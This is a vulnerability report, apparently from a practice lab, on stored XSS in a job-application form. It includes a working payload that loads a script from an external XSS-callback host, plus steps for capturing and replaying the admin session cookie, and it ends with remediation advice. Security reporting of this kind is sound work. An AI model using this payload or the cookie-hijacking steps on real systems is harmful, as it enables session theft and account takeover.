## Title
Stored XSS in HireFlow Application Form Leads to Admin Session Hijacking and Account Takeover

## OWASP - Vulnerability
OWASP Top 10 2025 - A05 Injection

## Description
A Stored Cross-Site Scripting (`XSS`) vulnerability exists in the Application form at `https://hireflow.pwnedbox.site/`. User input submitted to the `First Name, Last Name, Location, Cover Letter` fields is stored and rendered in the admin panel without context-aware output encoding. An unauthenticated attacker can submit an external script payload that fires when an administrator views the enquiry, capturing the admin's `PHPSESSID` and allowing full admin account takeover.

## Vulnerable Endpoint
`https://hireflow.pwnedbox.site/`

## Payload Used
```
  '"><script src=https://xss.report/c/cybrnoob></script>
```

## POC / Steps to Reproduce
1. Interact with the interface at `https://hireflow.pwnedbox.site/` and submit the payloads at the `Application` form as seen below.
    <img width="960" height="540" alt="SCR-20261130-scld" src="https://github.com/user-attachments/assets/56a25c83-b40a-499a-979e-55b79184047a" />
    <img width="960" height="540" alt="SCR-20261130-scys" src="https://github.com/user-attachments/assets/dac0d671-0dca-40f8-9006-a00bce29c8bb" />

2. Login to the admin panel to view the submitted enquiry and see if the payload is reflected in the source code.
  - Here it can be seen that it reflects in three input boxes.
    <img width="960" height="540" alt="SCR-20261130-sdem" src="https://github.com/user-attachments/assets/2cdb4371-1b5b-4108-9e1c-650cfa9fb9e8" />
    <img width="960" height="540" alt="SCR-20261130-sesv" src="https://github.com/user-attachments/assets/e107e0e1-cf9b-431e-bad2-7382fc75cb1d" />

3. The payload includes a callback to the attacker controlled domain wherein the captured session content will be displayed.
    <img width="960" height="540" alt="SCR-20261130-segn" src="https://github.com/user-attachments/assets/df32282c-8db8-46f4-966d-726a901ef4ef" />

4. Using the `PHPSESSID` captured at the attacker controlled domain, try to login to the admin panel.
  - Here we open an incognito window and successfully login to the admin account using the captured cookie.
    <img width="960" height="540" alt="SCR-20261130-selh" src="https://github.com/user-attachments/assets/7d453a21-42d6-42db-8e50-231fc4a4fc30" />
    <img width="960" height="540" alt="SCR-20261130-senu" src="https://github.com/user-attachments/assets/e4b647c8-7084-4b33-85f2-e393b97a6e07" />

5. With the captured admin session, the attacker has full administrative access to the application, including viewing, modifying, or exfiltrating all stored content and any other data available to the admin role.

## Impact / Risk
1. An attacker can steal session cookies and impersonate any user who views the stored content.
2. Malicious script can display fake login forms, steal credentials, or perform administrative actions in the CMS origin.
3. The script can redirect users, alter page content, or perform actions on their behalf.

## Recommendation
1. Never trust any user input. Treat all parameters as untrusted.
2. Sanitize the input and remove HTML tags server-side instead of relying on a case-sensitive blocklist.
3. Apply context-aware HTML encoding on output so reflected input is rendered as text and never as executable markup.
4. For inline scripts, use JSON encoding plus HTML-safe escaping of <, >, &, ', and ".
5. Set the PHPSESSID cookie with HttpOnly, Secure, and SameSite=Strict/Lax so it cannot be read via JavaScript.
6. Use a vetted encoding library, add a restrictive Content Security Policy, and set HttpOnly and SameSite on session cookies as defense in depth.
